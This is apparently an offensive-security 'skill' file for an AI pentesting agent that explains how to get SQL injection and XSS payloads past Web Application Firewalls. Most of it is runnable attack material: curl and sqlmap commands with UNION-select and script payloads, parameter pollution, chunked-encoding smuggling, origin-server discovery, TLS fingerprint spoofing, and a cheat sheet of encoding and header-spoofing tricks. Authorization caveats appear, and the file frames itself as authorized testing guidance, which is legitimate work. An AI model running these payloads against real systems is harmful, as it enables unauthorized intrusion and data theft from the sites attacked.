---
name: offensive-waf-bypass
description: 'Gets injection and exploitation payloads past a Web Application Firewall during
  authorized web-app testing, once a real vulnerability is confirmed but the WAF is filtering
  the proof-of-concept. Covers WAF fingerprinting (wafw00f), the reason payloads get blocked,
  and the bypass families: payload obfuscation and encoding (URL/double-URL/Unicode/overlong
  UTF-8/HTML-entity, case and comment mangling for SQLi/XSS), request-parsing divergence
  (HTTP parameter pollution, chunked transfer-encoding, HTTP/2 :authority vs Host, JSON-in-SQL),
  transport tricks (JA3/JA4 TLS fingerprint alignment, HTTP/3), and going around the WAF
  entirely by finding and hitting the origin server (stale DNS A records, CloudFlair). Use
  when a WAF blocks a working payload, when fingerprinting a WAF, or when hunting the origin.
  Activates for WAF bypass, wafw00f, Cloudflare, ModSecurity, double encoding, sqlmap tamper,
  origin IP, and 403 blocked payload.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- WAF-bypass
- wafw00f
- payload-obfuscation
- double-encoding
- parameter-pollution
- origin-discovery
- sqlmap-tamper
- TLS-fingerprint
- ATT&CK-T1190
- ATT&CK-T1027
- ATT&CK-T1090
- OWASP-A03
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
source: https://github.com/SnailSploit/offensive-checklist/blob/main/waf-bypass.md
mitre_attack:
- T1190
- T1027
- T1090
owasp:
- A03:2021-Injection
related_skills:
- hunt-sqli
- hunt-xss
- offensive-parameter-pollution
- hunt-http-smuggling
---
# Offensive: WAF Bypass

## When to Use

Use this skill when you have already **confirmed a vulnerability** on an in-scope web
application (SQLi, XSS, SSRF, path traversal, etc.) but a Web Application Firewall is blocking
the payload that demonstrates it — the request returns a 403/challenge/block page while the
same logic works with a benign value. WAF bypass is not a vulnerability class; it is the
craft of expressing an existing exploit in a form the WAF's rules do not recognize while the
backend still parses it as the attack. A WAF sits in front of the app inspecting HTTP; you win
by exploiting a divergence between how the WAF parses a request and how the origin does.

Two strategic paths, in order of preference:

- **Go around the WAF** — if the origin server is reachable directly (leaked via stale DNS,
  Shodan, or CloudFlair), send the unmodified payload straight to it and skip inspection entirely.
- **Go through the WAF** — obfuscate/encode the payload, or exploit request-parsing divergence,
  so the WAF sees something benign and the backend sees the attack.

**Authorization:** only test targets in written scope. Origin discovery can surface unrelated
hosts — confirm each IP is in scope before sending payloads. WAF bypass generates malicious
traffic against production; get explicit permission and note that residential/proxy rotation
and TLS spoofing may cross rules-of-engagement lines.

## Prerequisites

- `wafw00f` (fingerprinting), `curl` (raw request control), `ffuf` (payload/param fuzzing).
- `sqlmap` with tamper scripts; a browser proxy (Burp/ZAP) for interactive replay.
- Origin discovery: `dig`/`securitytrails`/`shodan` CLI, `CloudFlair`, historical-DNS tools.
- TLS/transport: a `curl` built with HTTP/2 + HTTP/3, and a `uTLS`/`tls-client`-style client
  for JA3/JA4 alignment when TLS fingerprinting is the block.
- A confirmed vulnerability and its working payload (this skill assumes the bug is already found).

## The Bypass Gate (read first — non-negotiable)

**A bypass is proven only when the *malicious effect* fires through the WAF — not when a
request returns 200.** This is the grounding discipline for WAF evasion.

**NOT a bypass:**
- A 200 instead of a 403 — the WAF may have passed a payload the backend then rejected or
  neutralized (the injection did not execute).
- A payload that "looks unblocked" in Repeater with no observed effect (no SQL error, no
  alert/DOM change, no OOB callback).
- Reaching the origin IP but getting a default/parked response — that host may not serve the app.

**IS a bypass:**
- The same evidence you would require without a WAF: a SQL error / boolean-blind differential /
  OOB DNS callback for SQLi; script execution or DOM proof for XSS; the metadata/internal
  response for SSRF — obtained *through* the WAF (or the origin) with the evading payload.

If the effect does not fire, the payload was filtered or the backend rejected it — keep going;
do not claim a bypass from a status code alone.

## Workflow

### Step 1 — Fingerprint the WAF
Knowing the vendor tells you which parser quirks and encodings to try.
```bash
wafw00f -a https://target.com          # -a = report all matching WAFs
# Manual markers when wafw00f is inconclusive:
curl -sI https://target.com | grep -iE 'server|x-cdn|x-sucuri|cf-ray|x-amz|via'
curl -s -o /dev/null -c - https://target.com | grep -iE '__cf_bm|cf_clearance|AWSALB|incap_ses'
```
Cloudflare (`cf-ray`, `__cf_bm`, `/cdn-cgi/`), AWS WAF (`AWSALB`), Imperva (`incap_ses`,
`X-CDN: Incapsula`), Sucuri (`X-Sucuri-ID`), Akamai, F5, ModSecurity/NAXSI (open-source block
pages) each have distinct rule engines.

### Step 2 — Try to reach the origin directly (skip the WAF)
The cleanest bypass is not sending the payload through the WAF at all.
```bash
# Historical/stale A records often expose the pre-WAF origin IP
curl -s "https://api.securitytrails.com/v1/history/target.com/dns/a" -H "APIKEY: $ST_KEY"
# CloudFlair: match TLS certs on Censys to find origins behind Cloudflare
cloudflair target.com
# Once you have a candidate origin IP, force the vhost and confirm it serves the app
curl -sk --resolve target.com:443:<ORIGIN_IP> https://target.com/ -H 'Host: target.com'
```
If the origin answers as the real app, send your original payload there — no evasion needed.
Lock down: many origins only whitelist the WAF's IP ranges, so verify before relying on it.

### Step 3 — Payload obfuscation & encoding (SQLi / XSS)
When you must go through the WAF, mutate the payload so the signature misses but the backend
still parses it. See the Bypass Reference for the full menu; core moves:
```bash
# SQLi: case + inline comments + whitespace variants (backend collapses; WAF regex misses)
curl -sG "https://target.com/item" --data-urlencode "id=1 UnIoN/**/SeLeCt/**/1,2,3-- -"
# SQLi: JSON-in-SQL (many WAFs do not parse JSON operators as SQL) - CVE-2023-50969 class
curl -s "https://target.com/api/item" -H 'Content-Type: application/json' \
  --data '{"id":{"$gt":"0 UNION SELECT username,password FROM users-- -"}}'
# XSS: alternative tags + entity/unicode escaping to dodge keyword blocklists
curl -sG "https://target.com/search" --data-urlencode "q=<svg/onload=alert(1)>"
```
Let `sqlmap` automate tamper chains once you have a lead:
```bash
sqlmap --url "https://target.com/item?id=1" --tamper=space2comment,charencode,between --random-agent --batch
```

### Step 4 — Exploit request-parsing divergence
Make the WAF and the origin disagree about *which value* is the parameter.
```bash
# HTTP Parameter Pollution: WAF inspects the first, backend uses the last (or vice-versa)
curl -sG "https://target.com/search" --data-urlencode "q=safe" --data-urlencode "q=<script>alert(1)</script>"
# HTTP/2 :authority vs Host: some WAFs validate Host but route on :authority
curl --http2 -H "Host: allowed.target.com" https://target.com/path
# Chunked transfer-encoding: WAFs that do not reassemble chunks miss the payload
printf 'POST /q HTTP/1.1\r\nHost: target.com\r\nTransfer-Encoding: chunked\r\n\r\n41\r\nid=1 UNION SELECT ...\r\n0\r\n\r\n' | openssl s_client -quiet -connect target.com:443
```
Which layer wins the precedence is vendor-specific — test with a benign marker first, then swap
the payload into the position the backend honors. See `offensive-parameter-pollution` for the
full precedence matrix.

### Step 5 — Transport-layer evasion
When the block is on *how you connect*, not what you send.
```bash
# Origin-direct via SNI/Host split (filters that trust SNI only)
curl -k --connect-to app.target.com::<ORIGIN_IP> -H "Host: app.target.com" https://app.target.com/
# HTTP/3 where the WAF only deeply inspects HTTP/1.1 and HTTP/2
curl --http3 https://target.com/path
```
If the WAF blocks on TLS fingerprint (JA3/JA4 mismatch flags your tooling as a bot), drive the
request through a client that mirrors a real browser's cipher/ALPN/extension order (uTLS /
tls-client) rather than default OpenSSL. Residential/mobile proxy rotation defeats IP-reputation
and rate-limit rules where the RoE permits it.

### Step 6 — Automate discovery of what slips through
```bash
# Fuzz encodings/positions of a payload marker and keep the ones that return the vuln signal
ffuf -w waf-bypass-payloads.txt:FUZZ \
  -u "https://target.com/item?id=FUZZ" -mr "SQL syntax|Warning: mysql" -mc all
```

### Step 7 — Reconfirm the effect through the WAF
Re-run the confirmed vulnerability's proof (SQL error / blind differential / OOB callback /
script execution) using the surviving payload. Only a fired effect proves the bypass (see the
Bypass Gate).

## Bypass Reference

When the WAF blocks a keyword/character, substitute an equivalent the backend still parses:
```
# Case / comments      SeLeCt   UN/**/ION   /*!50000UNION*/   uni%0bon (vertical tab)
# URL / double-URL     %55%4E%49%4F%4E (UNION)   / -> %2f -> %252f   %00 null truncation
# Unicode / overlong   alert   %u0055   overlong UTF-8 %c0%ae for '.'   pαram (homoglyph)
# HTML entities        javas&#99;ript:   &lt;svg onload=...&gt;   &#x61;lert
# SQLi keyword split   UNI/**/ON  SEL/**/ECT   'a'+'b' (MSSQL)  'a'||'b' (Oracle)  CONCAT (MySQL)
# SQLi encodings       0x53454C454354 (hex SELECT)   CHAR(49) for '1'   JSON operators {"$gt":..}
# XSS alt vectors      <svg onload=>  <details open ontoggle=>  <img src=x onerror=>  polyglots
# XSS obfuscation      eval(atob('...'))   window['al'+'ert']   setTimeout('al'+'ert(1)')
# Request divergence   HPP (id=safe&id=evil)   chunked TE   HTTP/2 :authority   duplicate headers
# Header spoof         X-Forwarded-For: 127.0.0.1   X-Forwarded-Host: attacker   X-Original-URL
# Transport            HTTP/3 / QUIC   SNI!=Host split   JA3/JA4 browser-aligned TLS   ECH
# Around the WAF       origin IP via stale A record / CloudFlair -> direct request
```
Vendor notes: Cloudflare AI-WAF weights low-signal fields lightly (payload in a multipart
`filename=`); AWS/Cloudflare/Imperva historically mis-parsed JSON-in-SQL; ModSecurity CRS is
regex-based and yields to comment/case/encoding mangling.

## Validation Gate (before reporting)

1. **What did you actually get through?** The vulnerability's real effect (SQL error / blind
   differential / OOB callback / executed script), obtained via the evading payload or the
   origin — not a 200 status code.
2. **What does the victim lose?** The severity of the underlying bug (data exfil, account
   takeover, RCE) — the WAF bypass is the delivery, the impact is the bug it delivered.
3. **Reproducible in scope?** The payload fires reliably (not intermittently — WAF ML models
   and rotating tokens cause flakiness), the endpoint is in scope, and any origin IP used is
   confirmed in scope and still serving the app.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Parser divergence** | WAF and origin disagree on how to parse a request (position, encoding, chunking) |
| **Origin bypass** | Reaching the backend server directly, skipping WAF inspection entirely |
| **Double encoding** | Encoding twice (`/`->`%2f`->`%252f`) so the WAF decodes once and misses the payload |
| **HPP** | HTTP parameter pollution: duplicate params exploited for WAF-vs-backend precedence gaps |
| **JA3/JA4** | TLS client fingerprints WAFs use to flag non-browser tooling |
| **Domain fronting** | SNI of an allowed CDN domain while the encrypted Host targets a blocked one |

## Tools & Systems

- **wafw00f / IdentYwaf** — WAF fingerprinting from headers, cookies, and block pages.
- **curl** — raw control over method, headers, encoding, HTTP version, SNI, and origin routing.
- **ffuf** — fuzz encodings/positions and keep the payloads that return the vuln signal.
- **sqlmap tamper scripts** — automated SQLi payload obfuscation chains per WAF.
- **CloudFlair / securitytrails / Shodan** — origin-server discovery behind the WAF.
- **uTLS / tls-client** — browser-aligned TLS stacks to defeat JA3/JA4 fingerprinting.

## Common Pitfalls

- **Calling a 200 a bypass.** The WAF may pass a payload the backend then rejects; require the
  actual malicious effect (see the Bypass Gate).
- **Chasing the wrong origin.** A leaked IP that serves a parked/default page is not the app;
  confirm the vhost responds as the target before trusting it.
- **Ignoring stale DNS.** The most reliable "bypass" is often the exposed origin — always check
  historical A records before grinding on encodings.
- **Encoding the WAF *and* breaking the backend.** Over-obfuscation can make the origin fail to
  parse the payload too; verify the effect, not just that the WAF let it through.
- **Flaky ML-WAF results.** Adaptive/AI WAFs and rotating challenge tokens make a payload work
  intermittently — reproduce several times before reporting.
- **Scope creep via rotation.** Residential proxies and origin IPs can pull in out-of-scope
  infrastructure; confirm scope for every path used.

## Related Skills & Chains

- **hunt-sqli** — confirm the SQL injection first; this skill delivers the PoC past the WAF.
- **hunt-xss** — same: find the XSS, then obfuscate the payload through the filter.
- **offensive-parameter-pollution** — the precedence-divergence engine behind the HPP bypass here.
- **hunt-http-smuggling** — request-parsing desync (chunked/CL.TE) is a deeper WAF-vs-origin split.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit) and the offensive-checklist WAF-bypass notes, re-authored into Hannibal's skill
format. Techniques synthesized from public research — OWASP testing guidance, PortSwigger
research, and disclosed WAF-bypass writeups (JSON-in-SQL CVE-2023-50969 et al.).*
